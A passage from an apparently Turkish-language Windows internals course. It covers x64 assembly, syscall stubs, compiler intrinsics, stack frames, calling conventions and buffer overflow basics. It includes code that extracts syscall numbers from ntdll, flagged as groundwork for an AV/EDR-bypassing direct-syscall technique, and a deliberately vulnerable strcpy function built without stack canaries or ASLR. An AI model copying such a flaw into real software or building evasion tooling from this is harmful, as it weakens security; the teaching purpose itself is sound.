    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return;
    
    auto* pNtQSI = reinterpret_cast<uint8_t*>(
        GetProcAddress(hNtdll, "NtQuerySystemInformation")
    );
    if (!pNtQSI) return;
    
    std::cout << "\n=== ntdll!NtQuerySystemInformation (Syscall Stub) ===" << std::endl;
    std::cout << "Adres: 0x" << std::hex << reinterpret_cast<uintptr_t>(pNtQSI) << std::endl;
    
    // İlk ~20 byte'ı göster ve yorumla
    std::cout << "\nByte'lar ve Anlam:" << std::endl;
    for (int i = 0; i < 24; i++) {
        std::cout << "  [" << std::hex << std::setfill('0') << std::setw(2) << i << "] "
                  << std::setw(2) << static_cast<int>(pNtQSI[i]);
        
        // Bilinen kalıpları yorumla
        if (i == 0 && pNtQSI[0] == 0x4C && pNtQSI[1] == 0x8B && pNtQSI[2] == 0xD1)
            std::cout << "     ← mov r10, rcx";
        if (i == 3 && pNtQSI[3] == 0xB8)
            std::cout << "     ← mov eax, <syscall_number>";
        if (i == 4)
            std::cout << "     ← SSN byte 0: 0x" << std::setw(2) << static_cast<int>(pNtQSI[4]);
        if (i == 5)
            std::cout << "     ← SSN byte 1: 0x" << std::setw(2) << static_cast<int>(pNtQSI[5]);
        if (pNtQSI[i] == 0x0F && i + 1 < 24 && pNtQSI[i+1] == 0x05)
            std::cout << "     ← syscall";
        if (pNtQSI[i] == 0xC3)
            std::cout << "     ← ret";
        
        std::cout << std::endl;
    }
    
    // Syscall numarasını çıkar
    if (pNtQSI[3] == 0xB8) { // mov eax, imm32
        uint32_t ssn = *reinterpret_cast<uint32_t*>(&pNtQSI[4]);
        std::cout << "\n  Syscall Number (SSN): " << std::dec << ssn 
                  << " (0x" << std::hex << ssn << ")" << std::endl;
    }
    std::cout << std::dec;
}

int main() {
    std::cout << "=== Assembly / Makine Kodu Goruntuleyici ===" << std::endl;
    
    // 1. Kendi fonksiyonumuzun makine kodunu göster
    DumpFunctionBytes("TargetFunction(a, b) = a*b+42",
                      reinterpret_cast<void*>(&TargetFunction));
    
    // 2. Fonksiyonu çağır ve sonucunu doğrula
    int result = TargetFunction(6, 7);
    std::cout << "  TargetFunction(6, 7) = " << result 
              << " (beklenen: 84)" << std::endl;
    
    // 3. ntdll syscall stub'ını analiz et
    ShowSyscallStub();
    
    // 4. Bazı Windows API fonksiyonlarının giriş byte'larını göster
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (hKernel32) {
        auto* pVA = GetProcAddress(hKernel32, "VirtualAlloc");
        if (pVA) {
            DumpFunctionBytes("kernel32!VirtualAlloc (giriş)", 
                              reinterpret_cast<void*>(pVA), 32);
        }
    }
    
    return 0;
}
```

---

## 3.5 — Syscall Stub Anatomisi (Bölüm 9 ile Köprü)

Bölüm 9'da syscall akışını teorik olarak gördük. Şimdi o stub'ların **gerçek makine kodunu** okuyabiliriz:

```nasm
; ntdll!NtCreateFile — Windows 10/11 (tipik)
;
; Bu, her NT fonksiyonunun izlediği standarttır:

ntdll!NtCreateFile:
  4C 8B D1          mov r10, rcx        ; 1. parametreyi r10'a kopyala
                                         ; (SYSCALL talimatı RCX'i bozacak)
  B8 55 00 00 00    mov eax, 55h        ; Syscall numarası = 0x55
  F6 04 25 08 03    test byte [7FFE0308h], 1  ; SharedUserData kontrol
  FE 7F 00
  75 03             jne short use_int2e ; Eski yöntem gerekiyorsa
  0F 05             syscall             ; ★ Ring 0'a geçiş ★
  C3                ret                 ; Geri dön

use_int2e:
  CD 2E             int 2Eh             ; Eski yöntem (uyumluluk)
  C3                ret
```

**Her stub'daki sabit kalıp:**
```
4C 8B D1     → mov r10, rcx     (3 byte — her zaman aynı)
B8 xx xx 00 00 → mov eax, <SSN> (5 byte — SSN değişir)
...
0F 05        → syscall           (2 byte — her zaman aynı)
C3           → ret               (1 byte — her zaman aynı)
```

> **Neden önemli:** Bölüm 13'teki direct syscall tekniğinde, bu kalıbı **kendi kodumuzda** taklit edeceğiz. AV/EDR ise bu kalıbın ntdll **dışından** çağrılıp çağrılmadığını kontrol eder (stack analizi).

---

## 3.6 — NOP Sled, INT3 ve Hata Ayıklama Talimatları

```nasm
; ══════ NOP — No Operation ══════
90              nop                 ; 1 byte — hiçbir şey yapma
0F 1F 44 00 00  nop dword [rax+rax+0]  ; Multi-byte NOP (hizalama için)

; NOP kullanım alanları:
;   1. Kod hizalama (loop başlangıcını 16-byte sınırına hizala → cache verimliliği)
;   2. NOP sled (exploit'lerde shellcode'a güvenli iniş bölgesi)
;   3. Hot-patching (fonksiyon başına 5-byte NOP → runtime'da hook atma alanı)

; ══════ INT3 — Breakpoint ══════
CC              int 3               ; Software breakpoint — debugger durur
                                     ; Debugger olmadan #BP exception fırlatır

; INT3 kullanım alanları:
;   1. Debugger breakpoint'leri (Visual Studio bu byte'ı yazar)
;   2. Anti-debug: kendi kodumuza INT3 koyup exception handler'da kontrol
;   3. Padding: MSVC fonksiyonlar arasına 0xCC doldurur (güvenlik — yanlışlıkla
;      akış fonksiyon dışına çıkarsa crash olsun, sessizce devam etmesin)

; ══════ INT 2E — Eski syscall yöntemi ══════
CD 2E           int 2Eh             ; Windows NT syscall (x86 uyumluluk)

; ══════ UD2 — Undefined Instruction ══════
0F 0B           ud2                 ; Kasıtlı olarak #UD exception fırlatır
                                     ; __debugbreak() alternatifi, crash sonrası analiz
```

---

## 3.7 — MSVC Inline Assembly ve Intrinsic'ler

### 🔬 Teknik Derinlik

MSVC x64'te inline assembly (`__asm`) **desteklenmez**. Bunun yerine **intrinsic** fonksiyonlar kullanılır:

```cpp
// intrinsics_demo.cpp
// Derleme: cl /EHsc /W4 /std:c++17 /O2 intrinsics_demo.cpp

#include <Windows.h>
#include <intrin.h>
#include <iostream>
#include <bitset>
#include <cstdint>

int main() {
    std::cout << "=== Compiler Intrinsics Demo ===" << std::endl;
    
    // ── 1. PEB'e erişim (GS segment register) ──
    // __readgsqword: GS segment register'ından 64-bit okuma
    // x64'te GS:[0x60] = PEB pointer
    uint64_t peb = __readgsqword(0x60);
    std::cout << "\n  PEB adresi (GS:[0x60]): 0x" << std::hex << peb << std::endl;
    
    // TEB erişimi: GS:[0x30] = TEB (kendine pointer)
    uint64_t teb = __readgsqword(0x30);
    std::cout << "  TEB adresi (GS:[0x30]): 0x" << teb << std::endl;
    
    // ── 2. CPUID — CPU bilgisi ──
    int cpuInfo[4] = {0};
    __cpuid(cpuInfo, 0);  // Leaf 0: Vendor string
    
    char vendor[13] = {0};
    *reinterpret_cast<int*>(vendor + 0) = cpuInfo[1]; // EBX
    *reinterpret_cast<int*>(vendor + 4) = cpuInfo[3]; // EDX
    *reinterpret_cast<int*>(vendor + 8) = cpuInfo[2]; // ECX
    std::cout << "\n  CPU Vendor: " << vendor << std::endl;
    
    __cpuid(cpuInfo, 1); // Leaf 1: Feature flags
    bool hasSSE42 = (cpuInfo[2] >> 20) & 1;
    bool hasAVX   = (cpuInfo[2] >> 28) & 1;
    bool hasAES   = (cpuInfo[2] >> 25) & 1;
    std::cout << "  SSE4.2: " << (hasSSE42 ? "Evet" : "Hayir") << std::endl;
    std::cout << "  AVX   : " << (hasAVX   ? "Evet" : "Hayir") << std::endl;
    std::cout << "  AES-NI: " << (hasAES   ? "Evet" : "Hayir") << std::endl;
    
    // ── 3. RDTSC — Cycle counter ──
    uint64_t start = __rdtsc();
    
    // Basit bir iş yap
    volatile int sum = 0;
    for (int i = 0; i < 1000000; i++) sum += i;
    
    uint64_t end = __rdtsc();
    std::cout << std::dec << "\n  1M toplama dongusu: " << (end - start) 
              << " cycle" << std::endl;
    
    // ── 4. Bit manipulation intrinsics ──
    uint32_t val = 0x00A04080;
    
    unsigned long index;
    _BitScanForward(&index, val);  // En düşük set bitin pozisyonu
    std::cout << "\n  0x" << std::hex << val << " → en dusuk set bit: " 
              << std::dec << index << std::endl;
    
    _BitScanReverse(&index, val);  // En yüksek set bitin pozisyonu
    std::cout << "  0x" << std::hex << val << " → en yuksek set bit: " 
              << std::dec << index << std::endl;
    
    std::cout << "  popcount(" << std::hex << val << "): " 
              << std::dec << __popcnt(val) << " bit set" << std::endl;
    
    // ── 5. Byte swap (endianness dönüşümü) ──
    uint32_t original = 0x12345678;
    uint32_t swapped = _byteswap_ulong(original);
    std::cout << "\n  Byte swap: 0x" << std::hex << original 
              << " → 0x" << swapped << std::dec << std::endl;
    
    // ── 6. Debugger kontrolü ──
    if (IsDebuggerPresent()) {
        std::cout << "\n  [!] Debugger TESPIT EDILDI" << std::endl;
        // __debugbreak();  // INT3 fırlat — debugger'ı durdurur
    } else {
        std::cout << "\n  [+] Debugger tespit edilmedi" << std::endl;
    }
    
    return 0;
}
```

---

## 3.8 — Bölüm Özet Tablosu

| Kategori | Kritik Talimatlar | Kullanım Alanı |
|----------|-------------------|----------------|
| Veri taşıma | `MOV`, `LEA`, `MOVZX`, `MOVSX` | Her yerde |
| Aritmetik | `ADD`, `SUB`, `IMUL`, `DIV` | Hesaplamalar |
| Bitwise | `AND`, `OR`, `XOR`, `SHL`, `SHR`, `TEST` | Bayrak manipülasyonu |
| Stack | `PUSH`, `POP`, `CALL`, `RET` | Fonksiyon çağrıları |
| Dallanma | `CMP`, `JE/JNE/JG/JL/JA/JB`, `JMP` | Kontrol akışı |
| Sistem | `SYSCALL`, `INT 3`, `NOP`, `CPUID`, `RDTSC` | OS etkileşimi, debug |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Compiler Explorer" (Temel)
Aşağıdaki C++ fonksiyonlarını `/FA /O2` ile derle ve assembly çıktısını analiz et:
- Fibonacci (recursive vs iterative)
- Bubble sort
- Binary search
Her birinde derleyicinin hangi optimizasyonları yaptığını bul ve yorum yaz.

### Ödev 2: "Syscall Enumerator" (Orta)
ntdll.dll'in export tablosundaki tüm `Nt*` fonksiyonlarını tara, her birinin syscall numarasını (`mov eax, <SSN>` kalıbından) çıkar ve listele. Sonucu `NtFunctionName → SSN` formatında yazdır.

### Ödev 3: "Function Prologue Detector" (İleri)
Bir PE dosyasının `.text` section'ını tarayarak fonksiyon başlangıçlarını tespit et. Yaygın prologue kalıpları:
- `push rbp; mov rbp, rsp` (frame pointer)
- `sub rsp, XX` (stack allocation)
- `mov [rsp+XX], rbx` (callee-saved register kaydetme)

Bulunan fonksiyonların adreslerini ve prologue tiplerini listele.

---

*Sonraki Bölüm: **Bölüm 4 — Stack Frame, Calling Convention ve Buffer Overflow Temelleri***


# BÖLÜM 4: Stack Frame, Calling Convention ve Buffer Overflow Temelleri

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Stack, programın hafızasıdır — her fonksiyon çağrısı bir anı, her return bir geri dönüş. Ama stack aynı zamanda en çok saldırılan yapıdır. Buffer overflow keşfedileli 30+ yıl oldu ve hâlâ en yaygın güvenlik açığı kategorisidir."*

---

## 4.0 — Bu Bölümde Ne Öğreneceksin?

- **Stack**'in fiziksel yapısını ve neden aşağı doğru büyüdüğünü
- **Stack frame** kavramını — her fonksiyon çağrısının anatomisini
- **Win64 calling convention** (Microsoft x64) kurallarını tam detayıyla
- **cdecl, stdcall, fastcall** farkını (32-bit uyumluluk ve WinAPI için)
- **Buffer overflow** zafiyetinin mekanizmasını ve neden tehlikeli olduğunu
- **Stack canary, ASLR, DEP/NX** gibi savunma mekanizmalarını
- Tüm kavramları gösteren çalışan C++ projeleri

---

## 4.1 — Stack Nedir ve Nasıl Çalışır?

### 🏘️ Köylü Mantığı

Bir tabak yığını düşünün. En üste tabak koyarsın (push), en üstteki tabağı alırsın (pop). Ortadaki tabağa dokunamazsın — bu **LIFO** (Last In, First Out) yapısıdır.

Bilgisayardaki stack de aynıdır: fonksiyon çağrıldığında parametreler ve yerel değişkenler yığının üstüne konur, fonksiyon bitince kaldırılır.

Ama bir fark var: bilgisayar stack'i **aşağı doğru büyür**. Yani yeni veri ekledikçe adres **azalır**.

### 🔬 Teknik Derinlik

#### 4.1.1 — Stack Bellek Düzeni

```
Yüksek adres (stack'in tabanı)
┌──────────────────────────────────┐
│      main() stack frame          │
│  local vars, saved registers     │
├──────────────────────────────────┤
│      foo() stack frame           │  ← foo() main'den çağrıldı
│  return address to main          │
│  local vars                      │
├──────────────────────────────────┤
│      bar() stack frame           │  ← bar() foo'dan çağrıldı
│  return address to foo           │
│  local vars                      │
├──────────────────────────────────┤
│      (boş alan)                  │
│                                  │
│         ↓ büyüme yönü ↓         │  ← RSP buraya işaret eder
│                                  │
├──────────────────────────────────┤
│      Stack Guard Page            │  ← Erişilirse PAGE_GUARD exception
├──────────────────────────────────┤
│      (ayrılmamış bellek)         │
└──────────────────────────────────┘
Düşük adres
```

**Her thread'in kendi stack'i vardır:**
- Varsayılan boyut: **1 MB** (reserve), **4 KB** (initial commit)
- PE header'daki `SizeOfStackReserve` ve `SizeOfStackCommit` ile ayarlanır
- Stack taşması → `EXCEPTION_STACK_OVERFLOW` (0xC00000FD)

#### 4.1.2 — RSP (Stack Pointer) Register'ı

```nasm
; RSP her zaman stack'in tepesini (en düşük kullanılan adresi) gösterir.

push rax       ; RSP -= 8, sonra [RSP] = RAX
pop  rbx       ; RBX = [RSP], sonra RSP += 8

sub  rsp, 32   ; 32 byte stack alanı ayır (RSP aşağı gider)
add  rsp, 32   ; 32 byte stack alanını serbest bırak (RSP yukarı gider)
```

> **⚠️ Kritik Kural (Win64):** RSP her zaman **16-byte hizalı** olmalıdır (`RSP % 16 == 0`). CALL talimatı 8 byte push ettiği için, fonksiyon giriş noktasında RSP 16+8 = mod 8'dedir. Fonksiyon bunu düzeltmek zorundadır. Hizalama bozulursa SSE talimatları crash verir.

> [!CAUTION] **UB Tehlikesi: Stack Misalignment**
> Inline assembly veya manual stack manipülasyonu ile RSP hizalamasını bozarsan, `movaps` gibi SSE talimatları `EXCEPTION_ACCESS_VIOLATION` fırlatır. Derleyici RSP'nin hizalı olduğunu **varsayar** — bu varsayımı bozmak Undefined Behavior'dur.

---

## 4.2 — Stack Frame Anatomisi

### 🏘️ Köylü Mantığı

Her fonksiyon çağrısı stack'te bir "oda" açar. Bu odada:
- Geri dönüş adresi (hangi satırdan çağrıldı)
- Eski oda işaretçisi (önceki odaya nasıl dönülür)  
- Yerel değişkenler (fonksiyonun kendi eşyaları)
- Parametreler (fonksiyona verilen argümanlar)

### 🔬 Teknik Derinlik

#### 4.2.1 — Win64 Stack Frame Yapısı

```
Çağıran fonksiyon (caller) tarafı:
┌──────────────────────────────────────┐ ← Caller'ın RSP'si (16-byte hizalı)
│  [RSP+38h] 5. parametre (stack)     │  ← 5+ parametre varsa stack'e konur
│  [RSP+30h] Shadow space (R9 home)   │  ← 4. parametre için rezerv alan
│  [RSP+28h] Shadow space (R8 home)   │  ← 3. parametre için rezerv alan
│  [RSP+20h] Shadow space (RDX home)  │  ← 2. parametre için rezerv alan
│  [RSP+18h] Shadow space (RCX home)  │  ← 1. parametre için rezerv alan
├──────────────────────────────────────┤
│  [RSP+10h] Return Address           │  ← CALL talimatı tarafından push edilir
├──────────────────────────────────────┤ ← Callee'nin giriş noktası RSP'si
│                                      │
│  Çağrılan fonksiyon (callee) tarafı: │
│                                      │
│  Saved nonvolatile registers         │  ← push rbx, push rsi, push rdi...
│  Local variables                     │  ← sub rsp, XX ile ayrılır
│  (16-byte aligned)                   │
│                                      │
└──────────────────────────────────────┘ ← Fonksiyon içindeki RSP
```

**Shadow Space (Home Space):** Win64'e özgü, diğer platformlarda yoktur. Her fonksiyon çağrısından önce **en az 32 byte** (4 × 8 byte) stack alanı ayrılmalıdır. Bu alan, çağrılan fonksiyonun register parametreleri stack'e "dökmesi" (spill) için kullanılır. Debug build'lerde derleyici parametreleri buraya yazar.

#### 4.2.2 — Fonksiyon Prologue ve Epilogue

```nasm
; ══════ Tipik Fonksiyon Prologue (giriş) ══════
MyFunction:
    ; 1. Callee-saved register'ları kaydet (kullanacaklarımızı)
    push    rbx
    push    rsi
    push    rdi
    
    ; 2. Stack alanı ayır (yerel değişkenler + hizalama)
    sub     rsp, 40h          ; 64 byte yerel alan
    
    ; Artık frame hazır. Yerel değişkenler [rsp+0] ile [rsp+3Fh] arasında.
    ; Parametreler:
    ;   RCX = 1. param (veya [rsp+40h+18h+8*3] = original shadow space)
    ;   RDX = 2. param
    ;   R8  = 3. param
    ;   R9  = 4. param

    ; ... fonksiyon gövdesi ...

; ══════ Tipik Fonksiyon Epilogue (çıkış) ══════
    ; 3. Stack alanını geri ver
    add     rsp, 40h
    
    ; 4. Callee-saved register'ları geri yükle (ters sırada!)
    pop     rdi
    pop     rsi
    pop     rbx
    
    ; 5. Dönüş değeri RAX'ta olmalı
    ret                        ; Return adresini pop et ve oraya atla
```

#### 4.2.3 — Frame Pointer (RBP) Kullanımı

Optimizasyonsuz build'lerde RBP, stack frame'in sabit referans noktası olarak kullanılır:

```nasm
; Frame Pointer ile (Debug build, /Od):
MyFunction:
    push    rbp               ; Eski RBP'yi kaydet
    mov     rbp, rsp          ; RBP = mevcut stack tepesi (frame anchor)
    sub     rsp, 20h          ; Yerel değişkenler için alan
    
    ; Yerel değişkenler RBP'ye göre negatif offset:
    mov     dword [rbp-4],  0     ; int localA = 0;    [RBP-4]
    mov     dword [rbp-8],  0     ; int localB = 0;    [RBP-8]
    mov     qword [rbp-10h], 0    ; void* ptr = nullptr; [RBP-16]
    
    ; Parametreler RBP'ye göre pozitif offset:
    ; [RBP+10h] = 1. param shadow space
    ; [RBP+18h] = 2. param shadow space
    
    ; Epilogue:
    mov     rsp, rbp          ; Stack'i geri al
    pop     rbp               ; Eski RBP'yi geri yükle
    ret

; Frame Pointer OLMADAN (Release build, /O2):
; Derleyici RBP'yi genel amaçlı register olarak kullanır.
; Yerel değişkenler RSP'ye göre adreslenir.
; Bu daha verimli ama debug'ı zorlaştırır.
; /Oy- flag'i ile FPO devre dışı bırakılabilir.
```

### 📌 Mini Örnek: Stack Frame Görselleştirme

```cpp
// stack_frame_visualizer.cpp
// Derleme: cl /EHsc /W4 /std:c++17 /Od stack_frame_visualizer.cpp
//   (/Od = optimizasyon kapalı — frame pointer korunsun)

#include <iostream>
#include <iomanip>
#include <cstdint>
#include <intrin.h>

// Stack'teki bir adresi ve içeriğini göster
void ShowStackEntry(const char* label, void* addr, size_t offset = 0) {
    auto* ptr = reinterpret_cast<uint64_t*>(addr);
    std::cout << "  [RSP+" << std::hex << std::setfill('0') << std::setw(2) 
              << offset << "] 0x" << std::setw(16) 
              << reinterpret_cast<uintptr_t>(addr)
              << " → 0x" << std::setw(16) << *ptr
              << "  " << label << std::endl;
}

// Çağrılan fonksiyon — stack frame'i inceleyeceğiz
__declspec(noinline) void InnerFunction(int a, int b, int c, int d, int e) {
    // Yerel değişkenler
    volatile int localX = 0xAAAA;
    volatile int localY = 0xBBBB;
    volatile uint64_t localPtr = 0xDEADBEEFCAFEBABE;
    
    std::cout << "\n=== InnerFunction Stack Frame ===" << std::endl;
    std::cout << "  Parametreler: a=" << a << " b=" << b << " c=" << c 
              << " d=" << d << " e=" << e << std::endl;
    
    // RSP'yi oku
    uint64_t rsp;
    // MSVC x64'te inline asm yok, _AddressOfReturnAddress ile yaklaşalım
    void* retAddr = _AddressOfReturnAddress();
    
    std::cout << "\n  Return address konumu: 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(retAddr) << std::endl;
    std::cout << "  Return address degeri: 0x" 
              << *reinterpret_cast<uint64_t*>(retAddr) << std::endl;
    
    // Yerel değişkenlerin adresleri
    std::cout << "\n  Yerel degiskenler:" << std::endl;
    std::cout << "    &localX   = 0x" << reinterpret_cast<uintptr_t>(&localX) 
              << " (deger: 0x" << localX << ")" << std::endl;
    std::cout << "    &localY   = 0x" << reinterpret_cast<uintptr_t>(&localY) 
              << " (deger: 0x" << localY << ")" << std::endl;
    std::cout << "    &localPtr = 0x" << reinterpret_cast<uintptr_t>(&localPtr) 
              << " (deger: 0x" << localPtr << ")" << std::endl;
    
    // Adres ilişkileri
    auto retAddrVal = reinterpret_cast<uintptr_t>(retAddr);
    auto localXAddr = reinterpret_cast<uintptr_t>(&localX);
    
    std::cout << "\n  Stack buyume yonu:" << std::endl;
    std::cout << "    Return address: 0x" << retAddrVal << " (yuksek)" << std::endl;
    std::cout << "    localX        : 0x" << localXAddr << " (dusuk)" << std::endl;
    std::cout << "    Fark          : " << std::dec 
              << (retAddrVal - localXAddr) << " byte" << std::endl;
    std::cout << "    → Stack ASAGI buyuyor ✓" << std::endl;
    
    std::cout << std::dec;
}

__declspec(noinline) void OuterFunction() {
    volatile int outerLocal = 0x1234;
    std::cout << "OuterFunction: &outerLocal = 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(&outerLocal) << std::dec << std::endl;
    
    // 5 parametre: ilk 4 → RCX, RDX, R8, R9 / 5. → stack
    InnerFunction(10, 20, 30, 40, 50);
}

int main() {
    std::cout << "=== Stack Frame Visualizer ===" << std::endl;
    
    volatile int mainLocal = 0xFFFF;
    std::cout << "main: &mainLocal = 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(&mainLocal) << std::dec << std::endl;
    
    OuterFunction();
    
    // Stack derinliği
    std::cout << "\n--- Call Stack Derinligi ---" << std::endl;
    std::cout << "  main() → OuterFunction() → InnerFunction()" << std::endl;
    std::cout << "  Her cagri stack'te ~64-128 byte tuketiyor" << std::endl;
    std::cout << "  1 MB stack ile ~8000-16000 seviye recursion mumkun" << std::endl;
    
    return 0;
}
```

---

## 4.3 — Calling Convention'lar

### 🏘️ Köylü Mantığı

İki kişi telefonda konuşacak. Kurallar lazım: "Ben İngilizce konuşacağım, sen de İngilizce konuş. Ama yarın Almanca konuşalım." İşte calling convention = fonksiyonlar arası konuşma kuralları: parametreler nereye konur, kim stack'i temizler, dönüş değeri nerede.

### 🔬 Teknik Derinlik

#### 4.3.1 — Microsoft x64 Calling Convention (Birincil)

```
Parametre Geçiş Sırası:
  1. parametre → RCX (veya XMM0 float/double ise)
  2. parametre → RDX (veya XMM1)
  3. parametre → R8  (veya XMM2)
  4. parametre → R9  (veya XMM3)
  5+ parametreler → Stack (RSP+28h, RSP+30h, ...)

Dönüş Değeri:
  Integer/pointer → RAX
  Float/double    → XMM0
  128-bit veya struct → pointer ile (RCX'te gizli parametre)

Shadow Space: 32 byte (4 × 8) her zaman ayrılır

Stack Hizalama: 16-byte (CALL öncesi)

Volatile (caller-saved):  RAX, RCX, RDX, R8-R11, XMM0-XMM5
Non-volatile (callee-saved): RBX, RBP, RDI, RSI, RSP, R12-R15, XMM6-XMM15
```

```cpp
// Örnek: 6 parametreli fonksiyon çağrısı
int result = MyFunc(a, b, c, d, e, f);

// Derleyici şunu üretir:
//   mov  [rsp+28h], f_val    ; 6. param → stack
//   mov  [rsp+20h], e_val    ; 5. param → stack
//   mov  r9d, d_val          ; 4. param → R9
//   mov  r8d, c_val          ; 3. param → R8
//   mov  edx, b_val          ; 2. param → RDX
//   mov  ecx, a_val          ; 1. param → RCX
//   call MyFunc              ; Çağır
//   ; Sonuç EAX'ta (int dönüş)
```

#### 4.3.2 — 32-bit Calling Convention'lar (Windows API İçin)

Windows API'deki eski (32-bit) fonksiyonlar farklı convention'lar kullanır. Bunları still bilmek gerekir çünkü typedef'lerde `WINAPI`, `CALLBACK` gibi makrolara rastlarsın:

```
┌──────────────┬───────────────────┬────────────────┬──────────────────┐
│ Convention   │ Parametre Yönü    │ Stack Temizlik │ Kullanım         │
├──────────────┼───────────────────┼────────────────┼──────────────────┤
│ cdecl        │ Sağ→Sol (stack)   │ CALLER         │ C standart       │
│ stdcall      │ Sağ→Sol (stack)   │ CALLEE         │ Win32 API        │
│ fastcall     │ İlk 2: ECX,EDX   │ CALLEE         │ Hız gerektiren   │
│              │ Geri kalan: stack │                │                  │
│ thiscall     │ this: ECX         │ CALLEE         │ C++ member func  │
│              │ Geri kalan: stack │                │                  │
└──────────────┴───────────────────┴────────────────┴──────────────────┘
```

```cpp
// Windows API typedef'lerinde gördüğün makrolar:
#define WINAPI      __stdcall    // Windows API fonksiyonları
#define CALLBACK    __stdcall    // Callback fonksiyonları
#define APIENTRY    __stdcall    // WINAPI ile aynı
#define NTAPI       __stdcall    // NT native API

// 64-bit'te HEPSI aynı convention'a dönüşür (Microsoft x64).
// __stdcall, __cdecl, __fastcall → x64'te hepsi aynı, fark yok.
// Ama 32-bit uyumluluk veya WoW64 için farkı bilmek gerekir.
```

#### 4.3.3 — System V AMD64 ABI (Linux/macOS)

Windows ile karşılaştırma:

```
                  Microsoft x64              System V AMD64
                  ────────────               ──────────────
1. param:         RCX                        RDI
2. param:         RDX                        RSI
3. param:         R8                         RDX
4. param:         R9                         RCX
5. param:         Stack                      R8
6. param:         Stack                      R9
7+ param:         Stack                      Stack
Shadow space:     32 byte zorunlu            Yok (red zone var)
Red zone:         Yok                        128 byte (RSP altı)
```

> **Red zone:** System V'de RSP'nin altındaki 128 byte, interrupt'lardan korunur ve fonksiyonlar tarafından güvenle kullanılabilir. Windows'ta red zone **yoktur** — kernel callback'leri RSP altına yazabilir.

---

## 4.4 — Buffer Overflow Temelleri

### 🏘️ Köylü Mantığı

Bir bardağa su dolduruyorsun. Bardak 200 ml. Ama musluktan 500 ml gelirse ne olur? Su taşar ve yanındaki eşyaları ıslatır.

Buffer overflow tam budur: 200 byte'lık bir diziye 500 byte veri yazarsan, veri taşar ve yanındaki stack verilerini (return address dahil!) ezer. Saldırgan bu taşmayı kontrol ederse, **kendi kodunu çalıştırabilir**.

> [!CAUTION] **UB Tehlikesi: Buffer Overflow = Undefined Behavior**
> C/C++ standardına göre dizi sınırları dışına yazmak her zaman **Undefined Behavior**'dur. Derleyici bu durumun "asla olmayacağını" varsayabilir ve bounds-check'leri optimize edip silebilir. Pratikte return address ezilir ve arbitrary code execution mümkün olur — bu, tarihte en çok istismar edilen güvenlik açığı kategorisidir (CWE-121).

### 🔬 Teknik Derinlik

#### 4.4.1 — Stack Buffer Overflow Mekanizması

```
NORMAL DURUM:                    OVERFLOW SONRASI:
┌────────────────────┐           ┌────────────────────┐
│  Return Address    │  ← Geri   │  AAAA AAAA AAAA    │ ← EZILDI! (RIP kontrol)
│  (main+0x42)       │  dönüş    │  (saldırganın adr) │
├────────────────────┤           ├────────────────────┤
│  Saved RBP         │  ← Eski   │  AAAA AAAA         │ ← EZILDI!
│  (0x00007FF...)    │  frame    │                    │
├────────────────────┤           ├────────────────────┤
│  buffer[24-31]     │           │  AAAA AAAA         │ ← taşma bölgesi
│  buffer[16-23]     │           │  AAAA AAAA         │ ← taşma bölgesi
│  buffer[8-15]      │           │  veri veri         │ ← orijinal alan
│  buffer[0-7]       │  ← 32B   │  veri veri         │ ← orijinal alan
├────────────────────┤  buffer   ├────────────────────┤
│  diğer yerel değ.  │           │  diğer yerel değ.  │
└────────────────────┘           └────────────────────┘
                                     ↑ RSP
```

#### 4.4.2 — Zafiyet Gösteren Kod

```cpp
// vulnerable_demo.cpp
// Derleme: cl /EHsc /W4 /std:c++17 /GS- /DYNAMICBASE:NO vulnerable_demo.cpp
//          /GS- = stack canary devre dışı (normalde YAPMAYIN!)
//          /DYNAMICBASE:NO = ASLR devre dışı (normalde YAPMAYIN!)
//
// ⚠️ BU KOD KASTENZAFİYETLİ YAZILMIŞTIR — EĞİTİM AMAÇLIDIR!
// Gerçek kodda BU TEHLİKELİ KALIPLARI KULLANMAYIN.

#include <iostream>
#include <cstring>
#include <cstdint>

// ── Zafiyetli fonksiyon ──
__declspec(noinline) void VulnerableFunction(const char* input) {
    char buffer[32];  // 32 byte'lık yerel buffer
    
    // ★ PROBLEM: strcpy sınır kontrolü yapmaz!
    // Input 32 byte'tan uzunsa buffer taşar.
    // Taşan veriler: buffer → saved RBP → return address
    strcpy(buffer, input);  // ASLA KULLANMAYIN!
    
    std::cout << "  Buffer: " << buffer << std::endl;
}

// ── Güvenli alternatif ──
__declspec(noinline) void SafeFunction(const char* input) {
    char buffer[32];
    
    // strncpy_s: sınır kontrolü yapar, null terminator garanti eder
    strncpy_s(buffer, sizeof(buffer), input, _TRUNCATE);
    
    std::cout << "  Buffer: " << buffer << std::endl;
}

// ── Buffer sınır kontrolü demo ──
void OverflowDemo() {
    std::cout << "=== Buffer Overflow Demo ===" << std::endl;
    
    // Stack layout'u göster
    volatile char buffer[32] = {0};
    volatile uint64_t canary = 0xDEADBEEFCAFEBABE;  // Koruma değeri
    
    std::cout << "\n  Buffer adresi   : 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(&buffer) << std::endl;
    std::cout << "  Canary adresi   : 0x" 
              << reinterpret_cast<uintptr_t>(&canary) << std::endl;
    std::cout << "  Canary degeri   : 0x" << canary << std::endl;
    
    ptrdiff_t distance = reinterpret_cast<const char*>(&canary) - 
                          reinterpret_cast<const char*>(&buffer);
    std::cout << "  Mesafe          : " << std::dec << distance << " byte" << std::endl;
    
    // Normal yazma
    std::cout << "\n-- Normal yazma (32 byte icinde) --" << std::endl;
    memset(const_cast<char*>(buffer), 'A', 16);  // 16 byte — güvenli
    std::cout << "  Canary saglam mi: " 
              << (canary == 0xDEADBEEFCAFEBABE ? "EVET ✓" : "HAYIR ✗ (overflow!)") 
              << std::endl;
    
    // Taşmayı simüle et (gerçek exploit değil, sadece canary kontrolü)
    // NOT: Gerçek bir exploit return address'i ezerdi, biz sadece
    //      kavramı göstermek için komşu değişkeni kontrol ediyoruz.
}

int main() {
    OverflowDemo();
    
    // ── Tehlikeli fonksiyonlar listesi ──
    std::cout << "\n\n=== Tehlikeli vs Guvenli Fonksiyonlar ===" << std::endl;
    std::cout << std::left;
    std::cout << "  " << std::setw(24) << "TEHLIKELI (KULLANMA!)" 
              << std::setw(24) << "GUVENLI ALTERNATIF" << std::endl;
    std::cout << "  " << std::string(48, '-') << std::endl;
